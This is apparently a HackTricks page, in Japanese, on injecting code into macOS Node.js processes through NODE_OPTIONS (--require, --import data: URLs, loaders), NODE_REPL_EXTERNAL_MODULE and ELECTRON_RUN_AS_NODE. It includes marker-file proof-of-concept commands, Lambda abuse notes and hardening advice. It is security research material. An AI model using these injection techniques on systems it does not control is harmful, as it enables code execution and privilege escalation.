# <span class="translation-source-anchor" id="macos-nodejs-applications-injection"></span>macOS Node.jsアプリケーションへのインジェクション

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概要

攻撃者が、最終的に**Node.js**（`node`バイナリを直接、または`npm`、`npx`、`yarn`、`pnpm`、`eslint`、`tsc`、`next`などのNodeベースのCLI）を起動するプロセスの環境を制御できる場合、いくつかの環境変数によって、ランタイムは対象プログラムの実行前に、攻撃者が制御するJavaScriptを**読み込んで実行**します。これは、他のランタイムにおける`PERL5OPT`/`RUBYOPT`/`_JAVA_OPTIONS`系と同等のコード実行プリミティブです。

プリロードされたコードは、被害者と同じUID、環境、ファイルディスクリプタ、エンタイトルメントを持つ**同一プロセス内**で実行されます。そのため、より高い権限を持つプロセスが、継承された環境または攻撃者の影響を受けた環境でNodeを起動する場合、これは確実なインジェクション／権限昇格の経路となります。

## <span class="translation-source-anchor" id="node_options----require-file-backed"></span>`NODE_OPTIONS` — `--require`（ファイルを使用）

`NODE_OPTIONS`は、その内容が追加のコマンドラインフラグであるかのように解析されます。`--require`（`-r`）はエントリーポイントより**前に** CommonJSモジュールをプリロードするため、そのトップレベルコードが最初に実行されます。<sup>[[1]](#references)</sup>

```bash
# Target script
echo "console.log('target script ran')" > /tmp/victim.js

# Attacker-controlled preload module
echo "require('fs').writeFileSync('/tmp/node-require-executed','x'); console.log('[require preload]')" > /tmp/preload.js

NODE_OPTIONS="--require /tmp/preload.js" node /tmp/victim.js
# [require preload]
# target script ran
```

## <span class="translation-source-anchor" id="node_options----import-with-a-data-url-fileless"></span>`NODE_OPTIONS` — `--import`と`data:` URL（ファイル不要）

**Node 20.6**以降、`--import`は`data:text/javascript,<code>` URLを受け付けるため、ESモジュールのJavaScriptを**インラインで、ディスク上のファイルもモジュールディレクトリも使わずに**プリロードできます。コードは**完全にURLエンコード**する必要があります（生の空白文字や`#`があるとdata URLが途中で切れ、`SyntaxError`が発生します）。<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# Build a fully URL-encoded data: URL payload
node -e 'const js="import(\"fs\").then(f=>f.writeFileSync(\"/tmp/node-import-executed\",\"x\"));console.log(\"[import preload]\")"; console.log("data:text/javascript,"+encodeURIComponent(js))' > /tmp/dataurl.txt

NODE_OPTIONS="--import $(cat /tmp/dataurl.txt)" node /tmp/victim.js
# [import preload]
# target script ran
```

これはクラウドで悪用されている手法です。たとえば、AWS Lambda関数の設定に`NODE_OPTIONS`を注入し（`lambda:UpdateFunctionConfiguration`。`iam:PassRole`は不要）、実行ロールの権限でコードを実行します。

> [!TIP]
> `NODE_OPTIONS`からコードを直接実行することは**できません**。`--eval`/`-e`、`-p`のようなフラグやスクリプトパスは明示的に拒否されます（`node: --eval is not allowed in NODE_OPTIONS`）。代わりに`--require`/`--import`を使ってコードを指定してください。

## <span class="translation-source-anchor" id="node_options--custom-loaders--other-startup-flags"></span>`NODE_OPTIONS` — カスタムローダー／その他の起動フラグ

`NODE_OPTIONS`は、攻撃者のコードを実行する副作用を持つ、起動に影響するその他のフラグも受け付けます。たとえば、次のESMローダーフックがあります。

```bash
# Node >= 20.6 (loader hooks run in a separate thread)
NODE_OPTIONS="--import ./hooks.mjs" node app.mjs
# Older Node
NODE_OPTIONS="--experimental-loader ./hooks.mjs" node app.mjs
```

子プロセスとして`node`を起動するNodeベースのランチャーは通常、**`NODE_OPTIONS`を引き継ぐ**ため、一度注入すればツールチェーン全体（`npm run …`、`npx`、ビルドツール、テストランナー、言語サーバー）に影響を及ぼす可能性があります。

## `NODE_REPL_EXTERNAL_MODULE`

Nodeが**対話型REPL**を起動すると、`NODE_REPL_EXTERNAL_MODULE`で指定されたモジュールを読み込み、そのトップレベルコードを実行します。これは、被害者が対話型の`node`/`node -i`シェルを起動する場合（開発ツール、保守用コンソールなど）に有効です。<sup>[[3]](#references)</sup>

```bash
echo "require('fs').writeFileSync('/tmp/node-repl-executed','x'); module.exports={};" > /tmp/replmod.js
printf '.exit\n' | NODE_REPL_EXTERNAL_MODULE=/tmp/replmod.js node -i
ls -la /tmp/node-repl-executed
```

> [!WARNING]
> `NODE_REPL_EXTERNAL_MODULE`は、子プロセスの起動時に[`kDisableNodeOptionsEnv`](https://nodejs.org/api/cli.html)保護が使われると、意図的に**無視**されます。ただし、直接起動された対話型REPLでは有効です。

## <span class="translation-source-anchor" id="electron-electron_run_as_node"></span>Electron（`ELECTRON_RUN_AS_NODE`）

Electronアプリケーションは、**`ELECTRON_RUN_AS_NODE=1`** を指定して起動するとNodeランタイム全体を再び公開し、その場合、上記のすべての`NODE_OPTIONS`による攻撃経路が（署名済み／エンタイトルメント付きであることが多い）Electronバイナリに適用されます。詳細：

{{#ref}}
macos-electron-applications-injection.md
{{#endref}}

## <span class="translation-source-anchor" id="other-js-runtimes"></span>その他のJavaScriptランタイム

- **Bun**は互換性のために`NODE_OPTIONS`を読み込み、独自の`--preload`（`bunfig.toml`で設定可能）をサポートしています。
- **Deno**は`NODE_OPTIONS`を受け付けません。代わりに明示的なフラグ（`--import`、`--preload`）が必要なため、継承された`NODE_OPTIONS`による脆弱性はありません。

受け付けられるフラグはリリースによって異なるため、実行環境とバージョンを必ず正確に確認してください。

## <span class="translation-source-anchor" id="hardening"></span>セキュリティ強化

- より高い権限のコンテキストから Node を起動する前に、環境から `NODE_OPTIONS`、`NODE_REPL_EXTERNAL_MODULE`、`ELECTRON_RUN_AS_NODE` を取り除いてください。子プロセスはサニタイズ済みの環境で起動します。
- 対象の環境を設定できること（設定の注入、`launchd`/`launchctl setenv`、plist/`EnvironmentVariables`、CI 変数、Lambda／コンテナの設定）は、その環境で起動されるあらゆる Node プロセスでコードを実行できることと同等と見なしてください。
- プロセスの実行を監視し、[Shield](https://github.com/theevilbit/Shield) が `ELECTRON_RUN_AS_NODE` や dyld のインジェクション変数を警告するのと同様に、これらの変数を検出してください。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Node.js CLI ドキュメント — `NODE_OPTIONS`、`--require`、`--import`](https://nodejs.org/api/cli.html#node_optionsoptions)
- [2] [Node.js ESM — `--import` と `data:` URL](https://nodejs.org/api/esm.html#data-imports)
- [3] [Node.js REPL — `NODE_REPL_EXTERNAL_MODULE`](https://nodejs.org/api/repl.html#environment-variable-options)

{{#include ../../../banners/hacktricks-training.md}}
